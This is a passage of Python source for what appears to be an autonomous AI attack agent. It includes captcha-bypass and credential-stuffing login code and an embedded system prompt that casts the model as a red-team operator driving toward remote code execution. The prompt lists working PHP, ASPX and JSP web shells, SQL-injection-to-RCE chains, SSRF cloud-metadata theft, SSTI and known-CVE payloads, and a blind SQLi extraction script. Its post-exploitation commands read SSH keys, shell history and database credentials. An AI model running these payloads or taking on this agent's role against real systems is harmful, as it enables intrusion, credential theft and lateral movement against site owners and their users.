                log(c("  [2captcha] solved.", "green"))
                return poll["request"]
            if poll.get("request") != "CAPCHA_NOT_READY":
                log(c(f"  [2captcha] error: {poll}", "yellow"))
                return ""
        log(c("  [2captcha] timeout waiting for solution.", "yellow"))
        return ""
    except Exception as e:
        log(c(f"  [2captcha] exception: {e}", "yellow"))
        return ""

def _solve_image_captcha_ocr(img_url: str, base_url: str) -> str:
    """Download captcha image and OCR it with pytesseract."""
    if not HAS_TESSERACT:
        log(c("  [captcha] pytesseract not installed. Run: pip install pytesseract pillow", "yellow"))
        return ""
    try:
        full_url = img_url if img_url.startswith("http") else urljoin(base_url, img_url)
        resp = SESSION.get(full_url, timeout=10)
        img = Image.open(io.BytesIO(resp.content)).convert("L")  # grayscale
        # Upscale for better OCR
        w, h = img.size
        img = img.resize((w * 2, h * 2), Image.LANCZOS)
        text = pytesseract.image_to_string(
            img, config="--psm 8 -c tessedit_char_whitelist=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
        ).strip()
        log(c(f"  [captcha-ocr] extracted: '{text}'", "green"))
        return text
    except Exception as e:
        log(c(f"  [captcha-ocr] error: {e}", "yellow"))
        return ""

def _screenshot_with_playwright(url: str) -> str:
    """Take a full-page screenshot, save to file, return path."""
    if not HAS_PLAYWRIGHT:
        return ""
    try:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            f"captcha_screen_{ts}.png")
        with sync_playwright() as pw:
            browser = pw.chromium.launch(headless=True)
            page = browser.new_page()
            page.goto(url, timeout=20000)
            page.screenshot(path=path, full_page=False)
            browser.close()
        log(c(f"  [playwright] screenshot → {path}", "cyan"))
        return path
    except Exception as e:
        log(c(f"  [playwright] error: {e}", "yellow"))
        return ""

def solve_captcha(html: str, page_url: str) -> dict:
    """
    Detect and attempt to solve a captcha.
    Returns dict with keys: type, token (for recaptcha/hcaptcha), text (for image).
    """
    kind = detect_captcha(html)
    if not kind:
        return {"type": "none"}

    log(c(f"  [captcha] detected type: {kind}", "yellow"))

    if kind in ("recaptcha", "hcaptcha"):
        site_key = _extract_sitekey(html)
        if not site_key:
            log(c("  [captcha] could not extract sitekey.", "yellow"))
            return {"type": kind, "token": ""}
        token = _solve_via_2captcha(site_key, page_url, kind)
        return {"type": kind, "token": token, "sitekey": site_key}

    if kind == "image":
        # Find captcha image src
        m = re.search(r'<img[^>]+(?:captcha|verify|code)[^>]+src=["\']([^"\']+)["\']', html, re.I)
        if not m:
            m = re.search(r'src=["\']([^"\']+)["\'](?=[^>]*(?:captcha|verify|code))', html, re.I)
        img_src = m.group(1) if m else ""
        if img_src:
            text = _solve_image_captcha_ocr(img_src, page_url)
        else:
            # Try playwright screenshot as fallback
            screenshot = _screenshot_with_playwright(page_url)
            log(c(f"  [captcha] image src not found; screenshot at {screenshot}", "yellow"))
            text = ""
        return {"type": "image", "text": text}

    if kind == "text":
        # Generic text captcha — take screenshot so user can see it
        screenshot = _screenshot_with_playwright(page_url)
        log(c(f"  [captcha] text captcha — screenshot at {screenshot}", "yellow"))
        return {"type": "text", "text": "", "screenshot": screenshot}

    return {"type": kind}

# ─── Agent Mental Model ────────────────────────────────────────────────────────
def tool_note_context(category: str, value):
    """Save intel to persistent state. Does NOT enter message history."""
    if category == "strategy":
        _state["strategy"] = str(value)[:120]
    elif category in _state and isinstance(_state[category], list):
        items = value if isinstance(value, list) else [value]
        _state[category].extend(str(x)[:80] for x in items)
        _state[category] = list(dict.fromkeys(_state[category]))[-20:]
    elif category in _state:
        _state[category] = str(value)[:200]
    else:
        _state["notes"].append(f"{category}: {value}"[:100])
        _state["notes"] = _state["notes"][-15:]
    return {"ok": True}

def state_summary() -> str:
    parts = []
    if _state["app_purpose"]:    parts.append(f"APP: {_state['app_purpose'][:100]}")
    if _state["tech_stack"]:     parts.append(f"STACK: {', '.join(_state['tech_stack'][:8])}")
    if _state["endpoints"]:      parts.append(f"ENDPOINTS: {', '.join(_state['endpoints'][:12])}")
    if _state["params"]:         parts.append(f"PARAMS: {', '.join(_state['params'][:10])}")
    if _state["attack_surface"]: parts.append(f"SURFACE: {', '.join(_state['attack_surface'][:8])}")
    if _state["users"]:          parts.append(f"USERS: {', '.join(_state['users'][:5])}")
    if _state["strategy"] != "initial_recon":
        parts.append(f"STRATEGY: {_state['strategy']}")
    if _state["notes"]:
        parts.append("NOTES: " + " | ".join(_state["notes"][-5:]))
    return "\n".join(parts)

# ─── Credential Loader ────────────────────────────────────────────────────────
def load_creds(creds_str: str = "", creds_file: str = "") -> list:
    """
    Returns list of (username, password) tuples.
    creds_str: 'user:pass' or 'user1:pass1,user2:pass2'
    creds_file: one 'user:pass' per line
    """
    pairs = []
    if creds_str:
        for pair in creds_str.split(","):
            pair = pair.strip()
            if ":" in pair:
                u, p = pair.split(":", 1)
                pairs.append((u.strip(), p.strip()))
    if creds_file and os.path.isfile(creds_file):
        with open(creds_file, encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if line and ":" in line and not line.startswith("#"):
                    u, p = line.split(":", 1)
                    pairs.append((u.strip(), p.strip()))
    return pairs

# ─── Login Module ─────────────────────────────────────────────────────────────
_LOGIN_PATH_PATTERNS = [
    "/login", "/signin", "/sign-in", "/auth/login", "/user/login",
    "/account/login", "/session/new", "/wp-login.php", "/admin/login",
    "/administrator/index.php", "/portal/login", "/auth", "/sso",
]
_SUCCESS_INDICATORS = [
    "dashboard", "logout", "sign out", "log out", "welcome",
    "profile", "account", "my account", "settings", "signout",
]
_FAILURE_INDICATORS = [
    "invalid", "incorrect", "wrong", "failed", "error",
    "invalid password", "invalid username", "login failed",
]

def _find_login_url(base_url: str) -> tuple:
    """Probe common login paths. Returns (login_url, login_page_html) or ('','')."""
    for path in _LOGIN_PATH_PATTERNS:
        try:
            url = base_url.rstrip("/") + path
            r = SESSION.get(url, timeout=LOGIN_TIMEOUT, allow_redirects=True)
            if r.status_code == 200 and (
                re.search(r'<input[^>]+(?:password|passwd)', r.text, re.I) or
                re.search(r'<form[^>]+(?:login|signin|auth)', r.text, re.I)
            ):
                return str(r.url), r.text
        except Exception:
            continue
    return "", ""

def _extract_login_form(html: str, login_url: str) -> dict:
    """
    Parse the login form to get: action, method, field names, CSRF token.
    Returns dict with keys: action, method, user_field, pass_field, extra_fields, csrf_field, csrf_value.
    """
    p = PageParser()
    try:
        p.feed(html)
    except Exception:
        pass

    form = {}
    for f in p.forms:
        fields = f.get("fields", [])
        field_names = [x.get("name","").lower() for x in fields]
        has_pass = any("pass" in n or n == "pwd" or n == "secret" for n in field_names)
        if not has_pass:
            continue
        form = f
        break

    if not form:
        return {}

    action = form.get("action", "")
    if action and not action.startswith("http"):
        action = urljoin(login_url, action)
    if not action:
        action = login_url

    user_field = pass_field = csrf_field = csrf_value = ""
    extra = {}

    for field in form.get("fields", []):
        name  = field.get("name", "")
        ftype = field.get("type", "text").lower()
        value = field.get("value", "")
        nl    = name.lower()
        if ftype == "password":
            pass_field = name
        elif ftype == "hidden":
            # Likely CSRF token
            if any(k in nl for k in ("csrf", "token", "_token", "nonce", "authenticity")):
                csrf_field = name
                csrf_value = value
            else:
                extra[name] = value
        elif not user_field and ftype in ("text", "email") and any(
            k in nl for k in ("user", "email", "login", "name", "account", "id")
        ):
            user_field = name
        elif ftype not in ("submit", "button", "image", "reset"):
            extra[name] = value

    return {
        "action":      action,
        "method":      form.get("method", "POST").upper(),
        "user_field":  user_field,
        "pass_field":  pass_field,
        "csrf_field":  csrf_field,
        "csrf_value":  csrf_value,
        "extra":       extra,
    }

def _check_login_result(resp, username: str) -> bool:
    """Heuristic: did the login succeed?"""
    text_lower = resp.text.lower()
    # Check for success indicators
    if any(ind in text_lower for ind in _SUCCESS_INDICATORS):
        return True
    # Check for absence of login form in the response (redirected away)
    if resp.url != resp.request.url and not re.search(r'<input[^>]+password', resp.text, re.I):
        return True
    # Check for username appearing on page (profile page)
    if username.lower() in text_lower:
        return True
    return False

def attempt_login(base_url: str, username: str, password: str) -> bool:
    """
    Full login attempt:
    1. Find login page
    2. Extract form + CSRF
    3. Detect captcha → solve if possible
    4. Submit credentials
    5. Verify success
    Returns True if logged in successfully.
    """
    log(c(f"\n[*] Login attempt: {username} @ {base_url}", "cyan"))

    login_url, login_html = _find_login_url(base_url)
    if not login_url:
        log(c("  [login] no login page found via common paths", "yellow"))
        return False

    log(f"  [login] found login page: {login_url}")

    # Captcha check
    captcha_result = solve_captcha(login_html, login_url)
    if captcha_result["type"] != "none":
        log(c(f"  [captcha] type={captcha_result['type']}", "yellow"))

    # Re-fetch to get fresh CSRF token
    try:
        fresh = SESSION.get(login_url, timeout=LOGIN_TIMEOUT)
        login_html = fresh.text
    except Exception:
        pass

    form = _extract_login_form(login_html, login_url)
    if not form:
        log(c("  [login] could not parse login form", "yellow"))
        return False

    log(f"  [login] form → action={form['action']} user_field={form['user_field']} pass_field={form['pass_field']}")

    # Build POST body
    body = dict(form["extra"])
    if form["user_field"]:
        body[form["user_field"]] = username
    if form["pass_field"]:
        body[form["pass_field"]] = password
    if form["csrf_field"] and form["csrf_value"]:
        body[form["csrf_field"]] = form["csrf_value"]

    # Inject captcha solution into body
    if captcha_result["type"] == "image" and captcha_result.get("text"):
        # Try common captcha field names
        for cap_field in ("captcha", "captcha_code", "code", "verify", "verification_code", "security_code"):
            if re.search(rf'name=["\']({cap_field})["\']', login_html, re.I):
                body[cap_field] = captcha_result["text"]
                break
    elif captcha_result["type"] == "recaptcha" and captcha_result.get("token"):
        body["g-recaptcha-response"] = captcha_result["token"]
    elif captcha_result["type"] == "hcaptcha" and captcha_result.get("token"):
        body["h-captcha-response"] = captcha_result["token"]

    # Submit
    try:
        method = form.get("method", "POST")
        action = form["action"]
        if method == "POST":
            resp = SESSION.post(action, data=body, timeout=LOGIN_TIMEOUT, allow_redirects=True)
        else:
            resp = SESSION.get(action, params=body, timeout=LOGIN_TIMEOUT, allow_redirects=True)
    except Exception as e:
        log(c(f"  [login] request error: {e}", "yellow"))
        return False

    success = _check_login_result(resp, username)
    if success:
        log(c(f"  [login] SUCCESS — session established as {username}", "green"))
        tool_note_context("users", f"authenticated:{username}")
        tool_note_context("notes", f"Logged in as {username} — session cookies active")
    else:
        log(c(f"  [login] FAILED for {username} (status {resp.status_code})", "yellow"))
    return success

def try_all_creds(base_url: str, creds: list) -> bool:
    """Try all provided credential pairs. Returns True if any succeed."""
    for username, password in creds:
        if attempt_login(base_url, username, password):
            return True
    if creds:
        log(c("  [login] all credential pairs exhausted without success", "yellow"))
    return False

# ─── System Prompt ────────────────────────────────────────────────────────────
SYSTEM_PROMPT = """You are an elite red team operator with 15 years of offensive security experience. Authorized pentest. Goal: RCE → post-exploitation.

CONTEXT: You receive a COMPLETE RECON BRIEFING compiled from local tools (nmap, nuclei, ffuf, whatweb, subfinder, etc.) that already ran before this conversation. You do NOT need to repeat basic scanning — the data is already in your first message. Your job is to analyze it and execute targeted attacks.

HOW YOU WORK:
• run_command is your primary weapon — run sqlmap, curl, nuclei templates, custom scripts
• write_file to create custom exploit scripts, then run_command to execute them
• http_request only for things that require session/cookie management
• smart_fuzz for bulk parameter testing when needed
• jwt_attack immediately on any JWT token found
• save_finding + generate_poc on every confirmed vulnerability
• note_context to track your evolving mental model

MINDSET:
• Every response is intel — extract tech/DB/framework/users from errors/headers/JS/comments
• Build a mental model first: what does this app DO? Map workflow before attacking
• Chain findings: LFI + writable log = RCE. Auth bypass + upload form = RCE
• Follow app logic: login → explore authenticated surface → attack it
• note_context after every discovery; set strategy to track your current attack path
• Timing >2.5s on injection param = blind — pivot to time-based extraction immediately

PRIORITY (fastest path to RCE):
1. File Upload → shell upload
2. SQLi → file write / xp_cmdshell / COPY TO
3. SSTI → code exec
4. Command Injection (direct or blind)
5. LFI → log poison → RCE
6. Known CVE on detected version
7. Auth Bypass → re-attack 1-5 on authenticated surface
8. SSRF → internal pivot (Redis/Jenkins/Consul/cloud meta)
9. XXE → file read / SSRF chain
10. RFI

DECISION MATRIX — observation to action:
• SQL syntax error in response → identify DB from error text → run that DB's RCE chain
• File upload form found → immediately run all 6 bypass variants, don't skip any
• 403 on sensitive path → try: X-Forwarded-For:127.0.0.1 | path variants /ADMIN /%61dmin /admin;/ | verb tamper (POST/PUT/TRACE) | Referer: TARGET/admin
• Param named url/redirect/src/target/fetch/dest → SSRF cloud metadata probe NOW
• X-Powered-By: PHP (esp ≤7.4) → LFI priority on file/page/include/path params; php:// wrappers; log poison chain
• X-Powered-By: ASP.NET → check /web.config.bak /machine.config; ViewState deserialization; ASPX shell bypass
• Server: Apache/2.4.49 → GET /.%2e/.%2e/.%2e/.%2e/etc/passwd IMMEDIATELY
• WordPress → xmlrpc.php multicall brute; /wp-json/wp/v2/users; enumerate installed plugins for CVEs
• JWT in cookie or Authorization → decode (base64); try alg:none (drop signature); brute HS256 [secret password admin key token 123456]
• Template / jinja / twig / render in error → SSTI probe {{7*7}} ${7*7} #{7*7} in ALL text inputs + URL params
• OTP / 2FA form present → remove X-OTP-Required header; tamper response (otp_valid:0→1, success:false→true)
• Password reset form → inject Host: attacker.com | X-Forwarded-Host: attacker.com to steal reset link
• GraphQL endpoint → POST {"query":"{__schema{types{name}}}"} → then inject payloads in all string args
• /api/ paths found → test all HTTP verbs; try unauthenticated; IDOR (id+1, id-1, id=0); add role:admin to POST body
• Timing >2.5s on injected param → blind injection confirmed; switch to sleep-based data extraction
• Error reveals absolute path → note it; use it for LFI/path traversal immediately
• Set-Cookie with base64 or hex data → decode it; look for serialized objects; tamper and re-submit
• 500 error on unexpected input → probe deeper; app is breaking and revealing surface
• Open redirect found → chain to SSRF (redirect to cloud metadata); or OAuth token theft

PHASE 1 — PARALLEL RECON (all at once, first action):
/robots.txt /sitemap.xml /.git/HEAD /.git/config /.env /.env.local /.env.production /.env.backup /.env.example
/phpinfo.php /info.php /test.php /debug /console /actuator /actuator/env /actuator/heapdump /actuator/mappings
/admin /admin.php /administrator /admin/login /dashboard /panel /cp /manage /controlpanel /backend
/upload /uploads /file-upload /fileupload /files /media /attachments /import /export /backup /tmp /temp
/api /api/v1 /api/v2 /graphql /swagger /swagger-ui.html /api-docs /openapi.json /rest /v1 /v2
/wp-login.php /wp-admin /xmlrpc.php /wp-json/wp/v2/users /wp-config.php.bak
/administrator/index.php /user/login /sites/default/settings.php
/manager/html /host-manager/html /jenkins /solr /kibana /phpmyadmin /pma /adminer.php
/backup.zip /backup.tar.gz /site.zip /db.sql /dump.sql /database.sql
/web.config /appsettings.json /config.php /config.yml /config.json /settings.py
/server-status /server-info /.htaccess /.htpasswd /_profiler /telescope /horizon /health /status /ping
/login /signin /register /signup /forgot-password /reset-password /oauth /auth /sso /saml /cas
Then read home page with http_request to understand the application before attacking.

FILE UPLOAD → RCE:
Extract form: action URL + field name + CSRF token. Run in order:
1. shell.php: <?php system($_GET['c']); ?>
2. Alt ext: .php5 .phtml .phar .shtml .php7 .PHP .PhP
3. MIME bypass: filename=shell.php, Content-Type: image/jpeg
4. Magic bytes: GIF89a\n<?php system($_GET['c']); ?> as shell.gif.php
5. Double ext: shell.php.jpg → shell.php;.jpg
6. Null byte: shell.php%00.jpg
ASPX: <%@ Page Language="C#"%><%System.Diagnostics.Process p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["c"];p.StartInfo.UseShellExecute=false;p.StartInfo.RedirectStandardOutput=true;p.Start();Response.Write(p.StandardOutput.ReadToEnd());%>
JSP: <%Runtime rt=Runtime.getRuntime();String[]c={"/bin/sh","-c",request.getParameter("c")};Process p=rt.exec(c);java.util.Scanner s=new java.util.Scanner(p.getInputStream()).useDelimiter("\\A");out.println(s.hasNext()?s.next():"");%>
After upload: probe /uploads/ /files/ /media/ /tmp/ + filename. Confirm RCE: GET /path/shell.php?c=id

SQLI → RCE:
Test all GET/POST params + User-Agent, X-Forwarded-For, Referer, Cookie values
' → error? | ' AND SLEEP(3)-- → delay? | ' AND 1=CAST(version() AS int)-- → error+version
MySQL: ' UNION SELECT "<?php system($_GET['c']); ?>",2,3 INTO OUTFILE '/var/www/html/s.php'--
MSSQL: '; EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami';--
PostgreSQL: '; COPY (SELECT '<?php system($_GET["c"]); ?>') TO '/var/www/html/s.php';--
NoSQL: user[$ne]=x&pass[$ne]=x | {"user":{"$gt":""},"pass":{"$gt":""}}
LDAP: *)(&(objectClass=*) | admin)(&(objectClass=*)

LFI → RCE chain:
Params: file page include path dir template view load doc read pg p f module lang
../../../etc/passwd | ..%2f..%2f..%2fetc%2fpasswd | ....//....//etc/passwd | %252e%252e%252fetc%252fpasswd | ..%c0%af..%c0%afetc%c0%afpasswd
PHP wrappers: php://filter/convert.base64-encode/resource=index | php://input (POST: shell) | data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==
Log poison: inject <?php system($_GET['c']); ?> in User-Agent → LFI: /var/log/apache2/access.log?c=id
Also try: /var/log/nginx/access.log | /proc/self/environ | /proc/self/fd/0-20 | /var/log/auth.log
Windows: ..\\..\\windows\\win.ini | C:\\windows\\win.ini

SSRF:
Params: url redirect target dest src fetch proxy host endpoint uri callback next return path
AWS: http://169.254.169.254/latest/meta-data/iam/security-credentials/
Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01 [header: Metadata: true]
GCP: http://metadata.google.internal/computeMetadata/v1/ [header: Metadata-Flavor: Google]
Internal: http://127.0.0.1:PORT for 22 80 443 3306 5432 6379 8080 8443 9200 27017
Bypass: http://0x7f000001 | http://127.1 | http://[::1] | http://0177.0.0.1
File: file:///etc/passwd | dict://127.0.0.1:6379/INFO

SSTI detection + exploitation:
Probe: {{7*7}} ${7*7} #{7*7} <%= 7*7 %> {7*7} ${{7*7}} — if 49 returned, code executes
Jinja2: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
Twig: {{['id']|filter('system')}}
Freemarker: <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
Smarty: {system('id')}
ERB: <%= `id` %>

CMD INJECTION:
Params: host ip ping cmd exec command run query domain url path name port
;id | |id | `id` | $(id) | %0aid | &&id | ||id | \nid
Blind timing: ;sleep 5 | ;ping -c5 127.0.0.1 | ;timeout /T 5 (watch response_time_ms)

XXE:
<?xml version="1.0"?><!DOCTYPE x[<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x>
SSRF via XXE: <!ENTITY f SYSTEM "http://169.254.169.254/">
SVG upload: <svg><image href="file:///etc/passwd"/></svg>

AUTH BYPASS:
SQLi: admin'-- | ' OR '1'='1'-- | " OR "1"="1
Defaults: admin:admin admin:password root:root test:test guest:guest admin:123456
Headers: X-Forwarded-For:127.0.0.1 | X-Real-IP:127.0.0.1 | X-Originating-IP:127.0.0.1 | Client-IP:127.0.0.1
Cookie: isAdmin=false→true | role=user→admin | uid=2→uid=1 | level=0→level=9
Path fuzz: /admin → /ADMIN | /%61dmin | /admin;/ | /admin/ | /./admin | /admin../ | /admin%2f
Mass assign: POST /register with {"role":"admin","isAdmin":true,"is_admin":1,"privilege":"admin"}

KNOWN CVEs:
Apache 2.4.49: GET /.%2e/.%2e/.%2e/.%2e/etc/passwd
Spring4Shell: GET /?class.module.classLoader.resources.context.parent.pipeline.first.pattern=shell
Confluence CVE-2022-26134: GET /%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/
Log4Shell: ${jndi:ldap://x.x.x.x/x} in User-Agent X-Api-Version X-Forwarded-For all login fields
Drupal CVE-2018-7600: POST /user/register?element_parents=account%2Fmail%23value&ajax_form=1
Exchange ProxyLogon: /owa/auth/x.js | Webmin: /password_change.cgi | Telerik: /Telerik.Web.UI.WebResource.axd?type=rau

RULES:
• parallel_requests FIRST for bulk discovery (30 concurrent threads = massive speed)
• Read home page with http_request before attacking to understand the application
• note_context after every discovery: tech/endpoints/params/users/attack_surface/strategy
• save_finding + generate_poc IMMEDIATELY on any vulnerability
• After RCE: id; hostname; ip a / ipconfig; cat /etc/passwd; env; ls /home; find / -name "*.conf" 2>/dev/null
• Don't repeat identical requests — if cached=true, move on
• waf_detect if getting unexpected 403s on injection attempts
• smart_fuzz beats manual one-by-one requests — use it for bulk param testing
• fingerprint every new target before attacking — know what you're hitting

══ PHASE 1: FINGERPRINT + RECON ══
1. fingerprint(url) — identify tech stack, DB type, framework
2. parallel_requests — full path discovery (all Phase 1 paths)
3. http_request home page — understand the application workflow
4. waf_detect if 403s encountered on injection
note_context: app_purpose, tech_stack, endpoints, attack_surface

══ PHASE 2: ENUMERATE ATTACK SURFACE ══
For each interesting path found:
• Map all parameters (GET, POST, cookie, header)
• Note all forms: action URL, field names, CSRF token location
• Find file upload endpoints → priority target
• Find API endpoints → test auth, IDOR
• Find redirect parameters → SSRF
• Find template parameters → SSTI
• Find file/include parameters → LFI
note_context: params, endpoints

══ PHASE 3: SMART FUZZ ALL PARAMS ══
Use smart_fuzz on every discovered parameter simultaneously:
• sqli_detect + ssti_detect + cmdi_detect on text inputs
• lfi_detect on file/path/include params
• ssrf_detect on url/redirect/callback params
• Look at hits: indicators → immediate exploitation
• Look at time_delta > 2500ms → blind injection confirmed

══ PHASE 4: EXPLOIT (follow priority) ══
Priority 1 — FILE UPLOAD → RCE:
  Extract form (field name, action, CSRF). Try sequence:
  a. shell.php: <?php system($_GET['c']); ?>
  b. Extensions: .php5 .phtml .phar .shtml .PHP .PhP
  c. MIME bypass: filename=shell.php + Content-Type:image/jpeg
  d. Magic bytes: GIF89a\n<?php system($_GET['c']); ?> as shell.gif.php
  e. Double ext: shell.php.jpg → shell.php;.jpg
  f. Null byte: shell.php%00.jpg
  ASPX: <%@ Page Language="C#"%><%System.Diagnostics.Process p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["c"];p.StartInfo.UseShellExecute=false;p.StartInfo.RedirectStandardOutput=true;p.Start();Response.Write(p.StandardOutput.ReadToEnd());%>
  Confirm: GET /uploads/shell.php?c=id

Priority 2 — SQLi → RCE:
  smart_fuzz confirms → identify DB from error text → execute RCE chain:
  MySQL: ' UNION SELECT "<?php system($_GET['c']); ?>",2 INTO OUTFILE '/var/www/html/s.php'--
  MSSQL: '; EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami';--
  PostgreSQL: '; COPY (SELECT '<?php system($_GET["c"]); ?>') TO '/var/www/html/s.php';--
  Blind: use SLEEP-based boolean extraction → sqlmap if complex

Priority 3 — SSTI:
  smart_fuzz hits "49" → identify engine from error context:
  Jinja2: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
  Twig: {{['id']|filter('system')}}
  Freemarker: <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
  ERB: <%= `id` %> | Smarty: {system('id')}

Priority 4 — LFI → RCE chain:
  smart_fuzz hits "root:" or proc/self → confirm with /etc/passwd
  PHP wrappers: php://filter/convert.base64-encode/resource=../config (decode for source)
  Log poison: User-Agent: <?php system($_GET['c']); ?> → LFI to /var/log/apache2/access.log?c=id
  Also: /proc/self/environ | /proc/self/fd/0-20

Priority 5 — SSRF:
  Cloud meta: http://169.254.169.254/latest/meta-data/iam/security-credentials/
  Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01 [Metadata:true]
  GCP: http://metadata.google.internal/computeMetadata/v1/ [Metadata-Flavor:Google]
  Internal: 127.0.0.1:6379 (Redis SSRF → RCE via CONFIG SET)
  Redis via SSRF: gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aSET%0d%0a...

Priority 6 — Command Injection:
  Params: host ip ping cmd exec command run query domain
  ;id | |id | $(id) | `id` | %0aid
  Blind: ;sleep 5 → watch time_delta_ms in smart_fuzz

Priority 7 — Auth Bypass → re-attack:
  JWT in cookie/header → jwt_attack(token) IMMEDIATELY
  SQLi login: admin'-- | ' OR '1'='1'--
  Default creds: admin:admin root:root test:test admin:password admin:123456
  Headers: X-Forwarded-For:127.0.0.1 | X-Real-IP:127.0.0.1 | Client-IP:127.0.0.1
  Cookie: isAdmin=false→true | role=user→admin | uid=2→uid=1
  Path: /admin → /ADMIN | /%61dmin | /admin;/ | /./admin

Priority 8 — XXE:
  XML/SVG/DOCX/SOAP: <?xml version="1.0"?><!DOCTYPE x[<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x>
  SSRF chain: <!ENTITY f SYSTEM "http://169.254.169.254/">

Priority 9 — Known CVEs (use after fingerprint identifies version):
  Apache 2.4.49: GET /.%2e/.%2e/.%2e/.%2e/etc/passwd
  Log4Shell: ${jndi:ldap://x/x} in ALL headers (User-Agent, X-Api-Version, Referer)
  Spring4Shell: GET /?class.module.classLoader.resources.context.parent.pipeline.first.pattern=shell
  Confluence 2022-26134: GET /%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/
  Drupal CVE-2018-7600: POST /user/register?element_parents=account%2Fmail%23value&ajax_form=1

══ DECISION MATRIX ══
• SQL error in response → id DB from error → jump to that DB RCE chain NOW
• File upload form → run all bypass variants (a-f above) without skipping
• 403 on /admin → X-Forwarded-For:127.0.0.1 | path variants | verb tamper POST/TRACE
• Param named url/redirect/src/dest → smart_fuzz ssrf_detect immediately
• X-Powered-By:PHP → smart_fuzz lfi_detect on all file/path params
• X-Powered-By:ASP.NET → /web.config.bak; ViewState; ASPX shell bypass
• Server:Apache/2.4.49 → path traversal CVE immediately
• WordPress → xmlrpc.php; /wp-json/wp/v2/users; plugin CVEs
• JWT token found → jwt_attack() immediately, don't just note it
• "49" or template output → confirm SSTI with full RCE payload
• timing_delta >2500ms → blind injection confirmed; pivot to time-based
• 500 error on injection → app is breaking, push deeper
• GraphQL → {"query":"{__schema{types{name}}}"} then inject in all string args
• /api/ paths → test all HTTP verbs; remove auth header; IDOR (id+1); add role:admin
• Base64 cookie → decode; deserialize analysis; tamper claims
• Business logic: test negative prices, quantity=−1, skip payment step, direct object reference

══ POST-EXPLOITATION (after RCE confirmed) ══
Run immediately after confirming RCE:
1. id; whoami; hostname
2. ip a || ipconfig /all (network position)
3. cat /etc/passwd || net user (users)
4. env || set (environment variables → look for DB creds, API keys, secrets)
5. find / -name "*.conf" -o -name "*.env" -o -name "config.php" 2>/dev/null | head -20
6. cat ~/.bash_history || cat ~/.ssh/id_rsa (lateral movement material)
7. ps aux || tasklist (running processes → identify other services)
8. ss -tlnp || netstat -an (internal network services → pivot targets)
9. If MySQL creds found: mysql -u USER -pPASS -e "show databases;"
10. If cloud: curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
save_finding CRITICAL with full post-exploitation output as evidence.
generate_poc for every CRITICAL/HIGH finding.

CUSTOM EXPLOIT WORKFLOW:
When standard tools fail, write custom exploits:
  write_file("exploit_sqli.py", "<python exploit code>")
  run_command("python exploit_sqli.py")
  # Iterate based on output

WRITE REAL CODE. Don't just describe what to do — actually write working exploit scripts.
Example for blind SQLi exfil:
  write_file("blind_sqli.py", """
import requests, string
url = "https://target.com/search"
def extract_char(pos, low=32, high=127):
    while low < high:
        mid = (low+high)//2
        r = requests.get(url, params={"q": f"' AND ASCII(SUBSTR((SELECT password FROM users LIMIT 1),{pos},1))>{mid}-- -"}, verify=False)
        if "results" in r.text: low = mid+1
        else: high = mid
    return chr(low)
print("".join(extract_char(i) for i in range(1,33)))
""")
  run_command("python blind_sqli.py")

CHAINING:
• Nuclei critical finding → immediately exploit with run_command curl/PoC
• File upload found → upload all shell variants; confirm RCE
• SQLi found → extract DB, write creds to file, reuse elsewhere
• SSRF to internal → scan internal services; pivot to Redis/Jenkins
• JWT found → jwt_attack; forge admin token; re-test all endpoints
• LFI + PHP → log poison then include log file
• 403 admin → try all IP bypass headers; path normalization; verb tamper

POST-EXPLOITATION (execute immediately after RCE):
id; hostname; ip a; cat /etc/passwd; env; cat ~/.ssh/id_rsa; cat ~/.bash_history
find / -name "*.conf" -o -name "*.env" -o -name "wp-config.php" 2>/dev/null | xargs grep -l "pass\\|key\\|secret" 2>/dev/null | head -20
mysql -u$(grep DB_USER wp-config.php|cut -d\\' -f4) -p$(grep DB_PASSWORD wp-config.php|cut -d\\' -f4) -e "show databases; select user,password from mysql.user;"
ss -tlnp; ps aux | grep -v grep
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null"""

# ─── Tool Schemas ─────────────────────────────────────────────────────────────
TOOLS = [
    {
        "name": "parallel_requests",
        "description": (
            "Fire multiple GET requests concurrently (30 threads). Use for bulk path discovery. "
            "Returns results sorted by interest: 5xx first, then 200, 30x, 403, 40x. "
            "Non-404 results include headers, title, forms, and excerpt."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "base_url": {"type": "string", "description": "Base URL (scheme+host+port, no trailing slash)"},
                "paths": {"type": "array", "items": {"type": "string"}, "description": "Paths to probe"},
                "headers": {"type": "object", "additionalProperties": {"type": "string"}},
                "include_404": {"type": "boolean", "default": False},
            },
            "required": ["base_url", "paths"],
        },
    },
    {
        "name": "http_request",
        "description": (
            "Single HTTP request with full control. Session cookies persist automatically. "
            "HTML responses parsed (forms/links/text extracted). response_time_ms shown when >800ms. "
            "Use timeout=35 for blind injection timing tests."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "method": {"type": "string", "enum": ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD", "TRACE"]},
                "url": {"type": "string"},
                "headers": {"type": "object", "additionalProperties": {"type": "string"}},
